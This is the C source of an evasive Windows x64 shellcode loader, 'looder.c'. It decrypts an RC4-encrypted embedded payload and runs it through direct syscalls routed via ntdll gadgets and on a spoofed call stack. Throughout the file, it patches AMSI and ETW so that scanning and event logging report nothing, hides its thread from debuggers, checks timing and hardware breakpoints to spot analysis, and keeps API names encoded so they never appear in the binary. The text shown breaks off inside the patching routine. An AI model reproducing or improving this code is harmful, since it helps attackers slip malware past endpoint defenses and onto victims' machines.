/*
 * looder.c - a direct-syscall Windows x64 loader with the full evasion set.
 *
 * Target: Windows x64 (mingw-w64 / GCC).  No <windows.h>, no C runtime, no
 * imports at all.
 *
 * What this does that a plain direct-syscall loader does not:
 *
 *   1. The payload runs from an IMAGE backed page (.bss), never from a
 *      private allocation - there is no private executable memory for a
 *      kernel or hypervisor scanner to find.
 *   2. Every syscall goes through a `syscall; ret` gadget that already
 *      exists inside ntdll, so the loader never creates executable memory
 *      of its own either.
 *   3. The RSP spoof puts two ntdll addresses in front of the caller, and
 *      a fallback exists for machines with CET shadow stacks enabled.
 *   4. ETW is silenced before AMSI, and both before any other work, so the
 *      loader's own actions are not recorded.
 *   5. The AMSI/ETW patches are reverted as soon as the payload is done, so
 *      no standing evidence is left in memory.
 *   6. The thread's TEB is made to describe the fabricated stack, so a
 *      user mode stack walk sees a consistent picture.
 *   7. The fabricated stack is the size of the real one and carries a
 *      proper frame chain with shadow space.
 *   8. Every non-volatile register survives the payload, RBP points into
 *      the fabricated stack, and the volatile registers are cleared.
 *   9. The loader's own state (the real stack pointer, the ret gadget) is
 *      wiped from memory as soon as the payload returns.
 *  10. No API name exists in the binary in plaintext - they are decoded
 *      from an encoded table at the moment they are needed.
 *  11. The syscall stub does not use the canonical `mov eax, imm32` shape.
 *  12. The decoys carry structured, low entropy content and stay alive
 *      across the execution.
 *  13. A fast timing oracle: 100 ms instead of a second, plus a cycle to
 *      wall clock ratio check that catches single stepping.
 *  14. The loader verifies that its own image has not been tampered with.
 *
 * Modes:
 *   looder.exe                 run the payload in this process (default)
 *   looder.exe --detach        run it in a detached child instead
 *   looder.exe --no-patch      skip the AMSI/ETW patches
 *   looder.exe --quiet         minimal footprint: no anti-debug, no patches
 *   looder.exe --no-spoof      use the CET safe `call` entry
 *   looder.exe --payload       internal: the flag a detached child gets
 */

#include "pe.h"      /* hash_api, get_peb, get_module_by_hash, resolve_function,
                        follow_stub, decode_insn_len, resolve_stub_ex            */
#include "cmdline.h" /* cmdline_has_flag                                          */

/* ================================================================== */
/* 1. Configuration                                                     */
/* ================================================================== */

#define DECOY_COUNT        6
#define FAKE_STACK_FALLBACK (512 * 1024)
#define FAKE_STACK_FRAMES  18
#define FRAME_STRIDE       0x60
#define KEY_LENGTH         16
#define MAIN_KEY {0xde,0xad,0xbe,0xef,0xca,0xfe,0xba,0xbe,0x13,0x37,0x42,0x42,0x99,0x88,0x77,0x66}

#define PAYLOAD_AREA_SIZE  0x2000

#if (PAYLOAD_AREA_SIZE & 0xFFF) != 0
#error "PAYLOAD_AREA_SIZE must be a multiple of the page size"
#endif

#define TIMING_SLEEP_MS    100
#define PAYLOAD_MIN_INSNS  8

#ifndef ENABLE_AMSI_PATCH
#define ENABLE_AMSI_PATCH  1
#endif
#ifndef ENABLE_ETW_PATCH
#define ENABLE_ETW_PATCH   1
#endif
#ifndef ALLOW_DECOYS
#define ALLOW_DECOYS       1
#endif

/* ================================================================== */
/* 2. Supplementary structures and constants                            */
/* (MY_DOS_HEADER, MY_NT_HEADERS, MY_SECTION_HEADER, MY_EXPORT_DIRECTORY,
 *  LIST_ENTRY, MY_LDR_ENTRY, MY_PEB, MY_STARTUPINFOW, MY_PROCESS_INFORMATION,
 *  PAGE_*, MEM_*, TEB_STACK_*, KUSD_BASE, KUSD_TICK_COUNT_QUAD are all
 *  defined in winstructs.h, included via pe.h.)                        */
/* ================================================================== */

/* MEM_PRIVATE is not in winstructs.h */
#define MEM_PRIVATE          0x20000

/* KUSER_SHARED_DATA — tick multiplier offset (KUSD_BASE and
 * KUSD_TICK_COUNT_QUAD are in winstructs.h) */
#define KUSD_TICK_MULT_OFF   0x004

/* Debug-related process information classes and thread flags */
#define CONTEXT_DEBUG_REGISTERS    0x00110010u
#define PROCESS_DEBUG_PORT         0x07
#define PROCESS_DEBUG_OBJECT_HANDLE 0x1E
#define PROCESS_DEBUG_FLAGS        0x1F
#define THREAD_HIDE_FROM_DEBUGGER  0x11

/* GetProcessMitigationPolicy — policy IDs (winnt.h PROCESS_MITIGATION_POLICY).
 * ProcessUserShadowStackPolicy = 15, available on Windows 10 2004+ (Build 19041).
 * The corresponding struct is a DWORD of flags; bit 0 = EnableUserShadowStack. */
#define PROCESS_MITIGATION_USS_POLICY_ID 15u

/* ExecuteShellcode lifecycle result codes */
#define LOADER_OK        0  /* payload ran and returned */
#define LOADER_EINIT    -1  /* syscall initialisation failed */
#define LOADER_EUNSAFE  -2  /* anti-debug check failed */
#define LOADER_EPAYLOAD -3  /* decryption / validation failed */
#define LOADER_ESTACK   -4  /* fake-stack allocation failed */
#define LOADER_EPROT    -5  /* NtProtect on payload area failed */
#define LOADER_ECLEAN   -6  /* cleanup had non-fatal write-back failures */

/* x64 CONTEXT — abbreviated to the fields we read */
typedef struct {
    u64 P1Home, P2Home, P3Home, P4Home, P5Home, P6Home;
    u32 ContextFlags, MxCsr;
    u16 SegCs, SegDs, SegEs, SegFs, SegGs, SegSs;
    u32 EFlags;
    u64 Dr0, Dr1, Dr2, Dr3, Dr6, Dr7;
    u8  Reserved[0x4D0 - 0x78];
} MY_CONTEXT;

/* Process creation */
#define DETACHED_PROCESS_FLAG 0x00000008u
#define MAX_PATH_W            520

/* ================================================================== */
/* 3. Globals                                                          */
/* ================================================================== */

ptr g_RealRsp = 0;
ptr g_RetGadget = 0;
u64 g_ScReturn = 0;

static ptr g_hNtdll = 0, g_hKernel32 = 0;

static DWORD g_SsnAllocate = 0, g_SsnProtect = 0, g_SsnFree = 0, g_SsnDelay = 0;
static DWORD g_SsnQueryProcess = 0, g_SsnSetThreadInfo = 0, g_SsnGetContext = 0;
static DWORD g_SsnWriteVm = 0;

static ptr g_GadgetAllocate = 0, g_GadgetProtect = 0, g_GadgetFree = 0;
static ptr g_GadgetDelay = 0, g_GadgetQueryProcess = 0, g_GadgetSetThreadInfo = 0;
static ptr g_GadgetGetContext = 0, g_GadgetWriteVm = 0;

#define GADGET_POOL 64
static ptr  g_Pool[GADGET_POOL];
static DWORD g_PoolCount = 0, g_PoolSeq = 0;

#define RET_GADGETS 8
static ptr   g_RetPool[RET_GADGETS];
static DWORD g_RetPoolCount = 0, g_RetSeq = 0;

u64 g_NoSpoof = 0;

static int g_NoPatch = 0;
static int g_Quiet = 0;

static u64 g_RngState[4] = {0, 0, 0, 0};

extern unsigned char encrypted_shellcode[];
extern unsigned long encrypted_shellcode_len;

#ifdef LOADER_TRACE
#include <stdio.h>
#define TRACE(...) do { fprintf(stderr, "[trace] "); fprintf(stderr, __VA_ARGS__); fprintf(stderr, "\n"); fflush(stderr); } while (0)
#else
#define TRACE(...) do { } while (0)
#endif

/* ================================================================== */
/* 4. Small helpers                                                    */
/* ================================================================== */

static void ZeroBuf(volatile u8* p, usize n) { while (n--) *p++ = 0; }
static void CopyBuf(u8* d, const u8* s, usize n) { while (n--) *d++ = *s++; }

static u64 Rotl64(u64 x, int k) { return (x << k) | (x >> (64 - k)); }

static u64 RngNext(void) {
    u64* s = g_RngState;
    u64 result = Rotl64(s[1] * 5, 7) * 9;
    u64 t = s[1] << 17;
    s[2] ^= s[0]; s[3] ^= s[1]; s[1] ^= s[2]; s[0] ^= s[3];
    s[2] ^= t; s[3] = Rotl64(s[3], 45);
    return result;
}

static void RngSeed(u64 seed) {
    u64 z = seed;
    int i;
    for (i = 0; i < 4; i++) {
        z += 0x9E3779B97F4A7C15ull;
        u64 x = z;
        x = (x ^ (x >> 30)) * 0xBF58476D1CE4E5B9ull;
        x = (x ^ (x >> 27)) * 0x94D049BB133111EBull;
        g_RngState[i] = x ^ (x >> 31);
    }
    for (i = 0; i < 16; i++) (void)RngNext();
}

static u32 RngRange(u32 n) { return n ? (u32)(RngNext() % n) : 0; }

static void RngFill(u8* buf, usize n) {
    usize i = 0;
    while (i + 8 <= n) { u64 v = RngNext(); CopyBuf(buf + i, (const u8*)&v, 8); i += 8; }
    if (i < n) { u64 v = RngNext(); CopyBuf(buf + i, (const u8*)&v, n - i); }
}

/* ================================================================== */
/* 5. RC4                                                               */
/* ================================================================== */

typedef struct { u8 S[256]; int i, j; } RC4_CTX;

static void RC4_Init(RC4_CTX* ctx, const u8* key, DWORD keyLen) {
    int i, j = 0;
    for (i = 0; i < 256; i++) ctx->S[i] = (u8)i;
    ctx->i = ctx->j = 0;
    if (!keyLen) return;
    for (i = 0; i < 256; i++) {
        u8 t;
        j = (j + ctx->S[i] + key[i % keyLen]) & 0xFF;
        t = ctx->S[i]; ctx->S[i] = ctx->S[j]; ctx->S[j] = t;
    }
}

static void RC4_Crypt(RC4_CTX* ctx, u8* data, DWORD dataLen) {
    DWORD n;
    for (n = 0; n < dataLen; n++) {
        u8 t;
        ctx->i = (ctx->i + 1) & 0xFF;
        ctx->j = (ctx->j + ctx->S[ctx->i]) & 0xFF;
        t = ctx->S[ctx->i]; ctx->S[ctx->i] = ctx->S[ctx->j]; ctx->S[ctx->j] = t;
        data[n] ^= ctx->S[(ctx->S[ctx->i] + ctx->S[ctx->j]) & 0xFF];
    }
}

/* ================================================================== */
/* 6. Epilogue byte check (used by CollectRetGadgets)                   */
/*    decode_insn_len() is from pe.h                                    */
/* ================================================================== */

static int IsEpilogueByte(const u8* prev, int prevLen) {
    if (!prev || prevLen <= 0) return 0;
    if (prevLen == 1) {
        u8 b = prev[0];
        if (b == 0x5D || b == 0x5B || b == 0x5E || b == 0x5F || b == 0x5C) return 1;
        if (b == 0xC9) return 1;
        if (b == 0x90 || b == 0xCC) return 1;
        return 0;
    }
    if (prevLen >= 4 && prev[0] == 0x48 && prev[1] == 0x83 && prev[2] == 0xC4) return 1;
    return 0;
}

/* ================================================================== */
/* 7. Obfuscated API names                                              */
/*    No API name exists in the binary in plaintext.                   */
/*    hash_api() is from pe.h.                                         */
/* ================================================================== */

enum {
    NAME_NTDLL, NAME_KERNEL32, NAME_AMSI,
    NAME_NT_ALLOC, NAME_NT_PROTECT, NAME_NT_FREE, NAME_NT_DELAY,
    NAME_NT_QPROC, NAME_NT_SETTHR, NAME_NT_GETCTX, NAME_NT_WRITEVM, NAME_NT_TERM,
    NAME_SETCC, NAME_GETCMDLINE, NAME_GETMODPATH, NAME_CREATEPROC,
    NAME_CLOSEHANDLE, NAME_WAITSINGLE,
    NAME_AMSISCAN, NAME_AMSISESSION, NAME_ETWWRITE, NAME_ETWFULL, NAME_ETWXFER,
    NAME_LOADLIB, NAME_MITPOLICY, NAME_RTLUSTART, NAME_BASETHREAD, NAME_COUNT
};

#include "names_enc.h"

static const u8* const kEncTable[NAME_COUNT] = {
    kEnc_NTDLL, kEnc_KERNEL32, kEnc_AMSI,
    kEnc_NT_ALLOC, kEnc_NT_PROTECT, kEnc_NT_FREE, kEnc_NT_DELAY,
    kEnc_NT_QPROC, kEnc_NT_SETTHR, kEnc_NT_GETCTX, kEnc_NT_WRITEVM, kEnc_NT_TERM,
    kEnc_SETCC, kEnc_GETCMDLINE, kEnc_GETMODPATH, kEnc_CREATEPROC,
    kEnc_CLOSEHANDLE, kEnc_WAITSINGLE,
    kEnc_AMSISCAN, kEnc_AMSISESSION, kEnc_ETWWRITE, kEnc_ETWFULL, kEnc_ETWXFER,
    kEnc_LOADLIB, kEnc_MITPOLICY, kEnc_RTLUSTART, kEnc_BASETHREAD
};

__attribute__((noinline))
static int DecodeName(int id, char* buf) {
    const volatile u8* e = (const volatile u8*)kEncTable[id];
    int n = e[0], i;
    for (i = 0; i < n; i++) {
        u8 c = e[i + 1];
        c = (u8)((c ^ (u8)(0x5A + i * ENCODE_B)) + (u8)(i * ENCODE_A));
        buf[i] = (char)c;
    }
    buf[n] = 0;
    return n;
}

__attribute__((noinline))
static DWORD HashName(int id) {
    char buf[64];
    DecodeName(id, buf);
    return hash_api(buf);
}

/* ================================================================== */
/* 8. TEB access and own image base                                     */
/*    get_peb() and get_module_by_hash() are from pe.h.                */
/* ================================================================== */

static ptr GetTEB(void) {
    ptr p;
    __asm__ __volatile__("movq %%gs:0x30, %0" : "=r"(p));
    return p;
}

static ptr GetOwnImageBase(void) {
    MY_PEB* peb = (MY_PEB*)get_peb();
    return peb ? peb->ImageBaseAddress : 0;
}

/* ================================================================== */
/* 9. Assembly stubs                                                    */
/* ================================================================== */

/*
 * DoSyscall6(ssn, gadget, a1..a6)
 *
 * The gadget is entered with `jmp` so no return address of this module
 * is on the stack at kernel entry.  The 8 bytes that `call` would have
 * consumed are pre-allocated and filled with an ntdll `ret` address so
 * the kernel sees an ntdll frame above the caller.
 *
 * g_NoSpoof selects the CET-safe variant: a plain `call` (shadow stack
 * stays balanced) instead of the jmp + extra ret.
 */
__asm__(
    ".text\n"
    ".globl DoSyscall6\n"
    ".globl CallShellcodeFakeStack\n"
    ".intel_syntax noprefix\n"
    "DoSyscall6:\n"
    "    cmp  qword ptr [rip + g_NoSpoof], 0\n"
    "    jne  .Lcallform\n"
    "    lea  r11, [rdx + 0]\n"
    "    mov  r10, r8\n"
    "    mov  rax, r9\n"
    "    mov  rdx, rax\n"
    "    mov  r8,  qword ptr [rsp+0x28]\n"
    "    mov  r9,  qword ptr [rsp+0x30]\n"
    "    mov  rax, qword ptr [rsp+0x38]\n"
    "    mov  qword ptr [rsp+0x20], rax\n"
    "    mov  rax, qword ptr [rsp+0x40]\n"
    "    mov  qword ptr [rsp+0x28], rax\n"
    "    xor  eax, eax\n"
    "    mov  al, cl\n"
    "    mov  ah, ch\n"
    "    mov  rcx, qword ptr [rip + g_RetGadget]\n"
    "    sub  rsp, 8\n"
    "    mov  qword ptr [rsp], rcx\n"
    "    jmp  r11\n"
    ".Lcallform:\n"
    "    mov  r11, rdx\n"
    "    mov  r10, r8\n"
    "    mov  rax, r9\n"
    "    mov  rdx, rax\n"
    "    mov  r8,  qword ptr [rsp+0x28]\n"
    "    mov  r9,  qword ptr [rsp+0x30]\n"
    "    mov  rax, qword ptr [rsp+0x38]\n"
    "    mov  qword ptr [rsp+0x20], rax\n"
    "    mov  rax, qword ptr [rsp+0x40]\n"
    "    mov  qword ptr [rsp+0x28], rax\n"
    "    xor  eax, eax\n"
    "    mov  al, cl\n"
    "    mov  ah, ch\n"
    "    call r11\n"
    "    ret\n"
    "CallShellcodeFakeStack:\n"
    "    push rbx\n"
    "    push rbp\n"
    "    push rdi\n"
    "    push rsi\n"
    "    push r12\n"
    "    push r13\n"
    "    push r14\n"
    "    push r15\n"
    /* XMM6-XMM15 are nonvolatile under the Windows x64 ABI.
     * Save them before switching stacks so the payload cannot corrupt them.
     * movdqu is used (not movaps) because RSP may not be 16-byte aligned here. */
    "    sub  rsp, 0xA0\n"
    "    movdqu [rsp+0x00], xmm6\n"
    "    movdqu [rsp+0x10], xmm7\n"
    "    movdqu [rsp+0x20], xmm8\n"
    "    movdqu [rsp+0x30], xmm9\n"
    "    movdqu [rsp+0x40], xmm10\n"
    "    movdqu [rsp+0x50], xmm11\n"
    "    movdqu [rsp+0x60], xmm12\n"
    "    movdqu [rsp+0x70], xmm13\n"
    "    movdqu [rsp+0x80], xmm14\n"
    "    movdqu [rsp+0x90], xmm15\n"
    "    mov  r11, rcx\n"
    "    mov  qword ptr [rip + g_RealRsp], rsp\n"
    /* rdx = fs->rsp = frameBase (16-byte aligned).
     * CALL site RSP = frameBase (16n): satisfies the ABI requirement.
     * Payload entry RSP = frameBase-8 (16n-8): standard ABI entry alignment. */
    "    mov  rsp, rdx\n"
    "    lea  rbp, [rsp + 0x20]\n"
    "    xor  ecx, ecx\n"
    "    xor  edx, edx\n"
    "    xor  r8d, r8d\n"
    "    xor  r9d, r9d\n"
    "    xor  r10d, r10d\n"
    "    call r11\n"
    ".Lsc_ret:\n"
    "    mov  qword ptr [rip + g_ScReturn], rax\n"
    "    mov  rsp, qword ptr [rip + g_RealRsp]\n"
    "    movdqu xmm6,  [rsp+0x00]\n"
    "    movdqu xmm7,  [rsp+0x10]\n"
    "    movdqu xmm8,  [rsp+0x20]\n"
    "    movdqu xmm9,  [rsp+0x30]\n"
    "    movdqu xmm10, [rsp+0x40]\n"
    "    movdqu xmm11, [rsp+0x50]\n"
    "    movdqu xmm12, [rsp+0x60]\n"
    "    movdqu xmm13, [rsp+0x70]\n"
    "    movdqu xmm14, [rsp+0x80]\n"
    "    movdqu xmm15, [rsp+0x90]\n"
    "    add  rsp, 0xA0\n"
    "    pop  r15\n"
    "    pop  r14\n"
    "    pop  r13\n"
    "    pop  r12\n"
    "    pop  rsi\n"
    "    pop  rdi\n"
    "    pop  rbp\n"
    "    pop  rbx\n"
    "    ret\n"
    ".att_syntax\n"
);

NTSTATUS DoSyscall6(DWORD ssn, ptr gadget, ULONG64 a1, ULONG64 a2, ULONG64 a3,
                    ULONG64 a4, ULONG64 a5, ULONG64 a6);
void CallShellcodeFakeStack(ptr payload, ptr fakeStack);

/* ================================================================== */
/* 10. Syscall table                                                   */
/*     follow_stub() and resolve_stub_ex() are from pe.h.             */
/* ================================================================== */

/*
 * Collect `syscall; ret` gadgets from executable sections of a module.
 * Uses the canonical NT stub signature (4C 8B D1 B8 xx xx xx xx 0F 05 C3).
 */
static DWORD CollectStubGadgets(ptr module, ptr* out, DWORD max) {
    MY_DOS_HEADER* dos;
    MY_NT_HEADERS* nt;
    MY_SECTION_HEADER* s;
    DWORD i, found = 0;
    DWORD img_size;

    if (!module || !out || !max) return 0;
    dos = (MY_DOS_HEADER*)module;
    if (dos->e_magic != MY_DOS_SIGNATURE) return 0;
    if (dos->e_lfanew < (i32)sizeof(MY_DOS_HEADER) || dos->e_lfanew > 0x10000) return 0;
    nt = (MY_NT_HEADERS*)((u8*)module + dos->e_lfanew);
    if (nt->Signature != MY_NT_SIGNATURE) return 0;
    img_size = nt->OptionalHeader.SizeOfImage;
    if (!img_size) return 0;
    if (nt->FileHeader.SizeOfOptionalHeader < (u16)sizeof(MY_OPTIONAL_HEADER)) return 0;
    {
        usize sect_off  = (usize)dos->e_lfanew + sizeof(u32) + sizeof(MY_FILE_HEADER)
                          + (usize)nt->FileHeader.SizeOfOptionalHeader;
        usize sect_size = (usize)nt->FileHeader.NumberOfSections * sizeof(MY_SECTION_HEADER);
        if (sect_off > img_size || sect_size > img_size - sect_off) return 0;
    }
    s = (MY_SECTION_HEADER*)((u8*)nt + sizeof(u32) + sizeof(MY_FILE_HEADER) +
                             nt->FileHeader.SizeOfOptionalHeader);

    for (i = 0; i < nt->FileHeader.NumberOfSections && found < max; i++, s++) {
        u8 *start, *end, *p;
        if (!(s->Characteristics & MY_SCN_MEM_EXECUTE)) continue;
        if (!s->VirtualSize) continue;
        if (s->VirtualAddress == 0 || s->VirtualAddress >= img_size) continue;
        if (s->VirtualSize > img_size - s->VirtualAddress) continue;
        start = (u8*)module + s->VirtualAddress;
        end   = start + s->VirtualSize;
        p = start;
        while (p + 12 <= end) {
            if (p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8 &&
                p[8] == 0x0F && p[9] == 0x05 && p[10] == 0xC3) {
                out[found++] = (ptr)(p + 8);
                p += 12;
                continue;
            }
            p++;
        }
    }
    return found;
}

/* Collect `ret` instructions on verified instruction boundaries. */
static DWORD CollectRetGadgets(ptr module, ptr* out, DWORD max, int strict) {
    MY_DOS_HEADER* dos;
    MY_NT_HEADERS* nt;
    MY_SECTION_HEADER* s;
    DWORD i, found = 0;
    DWORD img_size;

    if (!module || !out || !max) return 0;
    dos = (MY_DOS_HEADER*)module;
    if (dos->e_magic != MY_DOS_SIGNATURE) return 0;
    if (dos->e_lfanew < (i32)sizeof(MY_DOS_HEADER) || dos->e_lfanew > 0x10000) return 0;
    nt = (MY_NT_HEADERS*)((u8*)module + dos->e_lfanew);
    if (nt->Signature != MY_NT_SIGNATURE) return 0;
    img_size = nt->OptionalHeader.SizeOfImage;
    if (!img_size) return 0;
    if (nt->FileHeader.SizeOfOptionalHeader < (u16)sizeof(MY_OPTIONAL_HEADER)) return 0;
    {
        usize sect_off  = (usize)dos->e_lfanew + sizeof(u32) + sizeof(MY_FILE_HEADER)
                          + (usize)nt->FileHeader.SizeOfOptionalHeader;
        usize sect_size = (usize)nt->FileHeader.NumberOfSections * sizeof(MY_SECTION_HEADER);
        if (sect_off > img_size || sect_size > img_size - sect_off) return 0;
    }
    s = (MY_SECTION_HEADER*)((u8*)nt + sizeof(u32) + sizeof(MY_FILE_HEADER) +
                             nt->FileHeader.SizeOfOptionalHeader);

    for (i = 0; i < nt->FileHeader.NumberOfSections && found < max; i++, s++) {
        u8 *start, *end, *p;
        const u8* prev = 0;
        int prevLen = 0, run = 0;
        if (!(s->Characteristics & MY_SCN_MEM_EXECUTE)) continue;
        if (!s->VirtualSize) continue;
        if (s->VirtualAddress == 0 || s->VirtualAddress >= img_size) continue;
        if (s->VirtualSize > img_size - s->VirtualAddress) continue;
        start = (u8*)module + s->VirtualAddress;
        end   = start + s->VirtualSize;
        p = start;
        while (p < end) {
            int len = decode_insn_len(p, (usize)(end - p));
            int ok;
            if (len <= 0) { p++; run = 0; prev = 0; prevLen = 0; continue; }
            ok = (p[0] == 0xC3) && run >= (strict ? 3 : 1);
            if (ok && strict && !IsEpilogueByte(prev, prevLen)) ok = 0;
            if (ok) {
                out[found++] = (ptr)p;
                if (found >= max) return found;
                prev = 0; prevLen = 0; run = 0;
                p += len;
                continue;
            }
            prev = p; prevLen = len;
            p += len;
            run++;
        }
    }
    return found;
}

static ptr AcquireGadget(ptr realGadget) {
    if (!g_PoolCount) return realGadget;
    g_PoolSeq++;
    if ((g_PoolSeq % 3) == 0) return realGadget;
    return g_Pool[(g_PoolSeq * 7) % g_PoolCount];
}

static ptr AcquireRetGadget(void) {
    if (!g_RetPoolCount) return g_RetGadget;
    g_RetGadget = g_RetPool[(g_RetSeq++) % g_RetPoolCount];
    return g_RetGadget;
}

static NTSTATUS DirectSyscall(DWORD ssn, ptr realGadget, ULONG64 a1, ULONG64 a2,
                              ULONG64 a3, ULONG64 a4, ULONG64 a5, ULONG64 a6) {
    AcquireRetGadget();
    return DoSyscall6(ssn, AcquireGadget(realGadget), a1, a2, a3, a4, a5, a6);
}

static NTSTATUS NtAllocate(ptr* base, usize* size, ULONG protect, ULONG type) {
    return DirectSyscall(g_SsnAllocate, g_GadgetAllocate, (ULONG64)(usize)-1,
                          (ULONG64)base, 0, (ULONG64)size, (ULONG64)type, (ULONG64)protect);
}

static NTSTATUS NtProtect(ptr* base, usize* size, ULONG newProt, ULONG* oldProt) {
    return DirectSyscall(g_SsnProtect, g_GadgetProtect, (ULONG64)(usize)-1,
                          (ULONG64)base, (ULONG64)size, (ULONG64)newProt, (ULONG64)oldProt, 0);
}

static NTSTATUS NtFree(ptr base) {
    usize sz = 0;
    return DirectSyscall(g_SsnFree, g_GadgetFree, (ULONG64)(usize)-1,
                          (ULONG64)&base, (ULONG64)&sz, (ULONG64)MEM_RELEASE, 0, 0);
}

static NTSTATUS NtDelay(BOOL alertable, i64* delay100ns) {
    return DirectSyscall(g_SsnDelay, g_GadgetDelay, (ULONG64)(u64)(alertable ? 1 : 0),
                          (ULONG64)delay100ns, 0, 0, 0, 0);
}

static NTSTATUS NtQueryProcess(DWORD cls, ptr info, ULONG len, ULONG* retLen) {
    return DirectSyscall(g_SsnQueryProcess, g_GadgetQueryProcess, (ULONG64)(usize)-1,
                          (ULONG64)cls, (ULONG64)info, (ULONG64)len, (ULONG64)retLen, 0);
}

static NTSTATUS NtSetThreadInfo(ptr handle, DWORD cls, ptr info, ULONG len) {
    return DirectSyscall(g_SsnSetThreadInfo, g_GadgetSetThreadInfo, (ULONG64)(usize)handle,
                          (ULONG64)cls, (ULONG64)info, (ULONG64)len, 0, 0);
}

static NTSTATUS NtGetContext(ptr handle, ptr ctx) {
    return DirectSyscall(g_SsnGetContext, g_GadgetGetContext, (ULONG64)(usize)handle,
                          (ULONG64)ctx, 0, 0, 0, 0);
}

static NTSTATUS NtWriteVm(ptr base, ptr buf, usize len, usize* written) {
    return DirectSyscall(g_SsnWriteVm, g_GadgetWriteVm, (ULONG64)(usize)-1,
                          (ULONG64)base, (ULONG64)buf, (ULONG64)len, (ULONG64)written, 0);
}

/* ================================================================== */
/* 11. Clocks                                                          */
/* ================================================================== */

static u64 GetTickCountQuad(void) {
    return *(volatile u64 *)((u8 *)KUSD_BASE + KUSD_TICK_COUNT_QUAD);
}

static u64 GetTickMs(void) {
    u32 mult = *(volatile u32 *)((u8 *)KUSD_BASE + KUSD_TICK_MULT_OFF);
    return (GetTickCountQuad() * (u64)mult) >> 24;
}

static u64 ReadTsc(void) {
    u32 lo, hi;
    __asm__ __volatile__("rdtsc" : "=a"(lo), "=d"(hi));
    return ((u64)hi << 32) | lo;
}

static void DelayMs(DWORD ms) {
    i64 li = -((i64)ms * 10000);
    NtDelay(MY_FALSE, &li);
}

/* ================================================================== */
/* 12. Anti-debug                                                      */
/* ================================================================== */

static int CheckPebFlags(void) {
    MY_PEB* peb = (MY_PEB*)get_peb();
    if (!peb) return 1;
    if (peb->BeingDebugged) return 1;
    if (*(volatile u32*)((u8*)peb + 0xBC) & 0x70) return 1;
    return 0;
}

static int CheckDebugPort(void) {
    u64 port = 0;
    ULONG retLen = 0;
    if (!g_SsnQueryProcess) return 0;
    if (!NT_SUCCESS(NtQueryProcess(PROCESS_DEBUG_PORT, &port, sizeof(port), &retLen))) return 0;
    return port != 0;
}

static int CheckDebugObject(void) {
    u64 handle = 0;
    ULONG retLen = 0;
    if (!g_SsnQueryProcess) return 0;
    if (!NT_SUCCESS(NtQueryProcess(PROCESS_DEBUG_OBJECT_HANDLE, &handle, sizeof(handle), &retLen))) return 0;
    return handle != 0;
}

static int CheckDebugFlags(void) {
    ULONG flags = 0;
    ULONG retLen = 0;
    if (!g_SsnQueryProcess) return 0;
    if (!NT_SUCCESS(NtQueryProcess(PROCESS_DEBUG_FLAGS, &flags, sizeof(flags), &retLen))) return 0;
    return flags == 0;
}

static int CheckHardwareBreakpoints(void) {
    MY_CONTEXT ctx;
    if (!g_SsnGetContext) return 0;
    ZeroBuf((volatile u8*)&ctx, sizeof(ctx));
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (!NT_SUCCESS(NtGetContext((ptr)-1, &ctx))) return 0;
    if (ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3) return 1;
    if (ctx.Dr7 & 0x0000000FULL) return 1;
    return 0;
}

static int CheckHeapFlags(void) {
    MY_PEB* peb = (MY_PEB*)get_peb();
    u8* heap;
    if (!peb || !peb->ProcessHeap) return 0;
    heap = (u8*)peb->ProcessHeap;
    return ((*(volatile u32*)(heap + 0x10) & 0x70) ||
            (*(volatile u32*)(heap + 0x14) & 0x70)) ? 1 : 0;
}

static int CheckTiming(void) {
    u64 t0, t1, ts0, ts1, elapsed, cycles;

    t0  = GetTickMs();
    ts0 = ReadTsc();
    DelayMs(TIMING_SLEEP_MS);
    ts1 = ReadTsc();
    t1  = GetTickMs();

    elapsed = t1 - t0;
    cycles  = ts1 - ts0;
    if (elapsed < TIMING_SLEEP_MS / 2) return 1;
    if (elapsed > (u64)TIMING_SLEEP_MS * 10) return 1;
    if (cycles == 0) return 1;
    if (cycles > elapsed * 10000000ull) return 1;
    return 0;
}

static int CheckImageIntegrity(void) {
    ptr base = GetOwnImageBase();
    MY_DOS_HEADER* dos;
    MY_NT_HEADERS* nt;
    if (!base) return 1;
    dos = (MY_DOS_HEADER*)base;
    if (dos->e_magic != MY_DOS_SIGNATURE) return 1;
    if (dos->e_lfanew < (i32)sizeof(MY_DOS_HEADER) || dos->e_lfanew > 0x10000) return 1;
    nt = (MY_NT_HEADERS*)((u8*)base + dos->e_lfanew);
    if (nt->Signature != MY_NT_SIGNATURE) return 1;
    if (nt->OptionalHeader.AddressOfEntryPoint >= nt->OptionalHeader.SizeOfImage) return 1;
    if (nt->OptionalHeader.NumberOfRvaAndSizes > 16) return 1;
    return 0;
}

static int IsSafeToExecute(void) {
    int bad = 0;
    if (g_SsnSetThreadInfo) NtSetThreadInfo((ptr)-1, THREAD_HIDE_FROM_DEBUGGER, 0, 0);
    if (CheckPebFlags())            bad = 1;
    if (CheckDebugPort())           bad = 1;
    if (CheckDebugObject())         bad = 1;
    if (CheckDebugFlags())          bad = 1;
    if (CheckHardwareBreakpoints()) bad = 1;
    if (CheckTiming())              bad = 1;
    if (CheckImageIntegrity())      bad = 1;
    (void)CheckHeapFlags();
    return !bad;
}

/* ================================================================== */
/* 13. AMSI / ETW - patched, then reverted                              */
/* ================================================================== */

#define MAX_PATCHES 8

typedef struct {
    ptr addr;
    u8  orig[8];
    u32 len;
} PATCH_REC;

static PATCH_REC g_Patches[MAX_PATCHES];
static DWORD g_PatchCount = 0;

static const u8 kPatchRet0[3] = { 0x31, 0xC0, 0xC3 };   /* xor eax,eax; ret */

static int ApplyPatch(ptr target, const u8* patch, u32 len) {
    const usize pageSize = 0x1000;
    ptr  page;
    usize delta, size;
    ULONG old = 0, restore = 0;
    usize written = 0;
    u8 saved[8];

    if (g_PatchCount >= MAX_PATCHES || len > 8) return 0;

    /* Capture originals BEFORE any write so RevertPatches can restore them. */
    CopyBuf(saved, (const u8*)target, len);

    /*
     * Write first and only fall back to opening the page up.
     *
     * NtWriteVirtualMemory on our own process can write over a read-only
     * page, so the common case needs no NtProtect at all - which means
     * there is no window in which ntdll or amsi is writable and
     * executable, and the syscall sequence does not contain the
     * "protect a code page to RWX" step that endpoint products look for.
     */
    if (NT_SUCCESS(NtWriteVm(target, (ptr)patch, len, &written))) {
        if (written == len) {
            PATCH_REC* r = &g_Patches[g_PatchCount++];
            r->addr = target;
            r->len  = len;
            CopyBuf(r->orig, saved, len);
            return 1;
        }
        /* Partial write: roll back the modified bytes before the slow path */
        if (written > 0) {
            usize rb = 0;
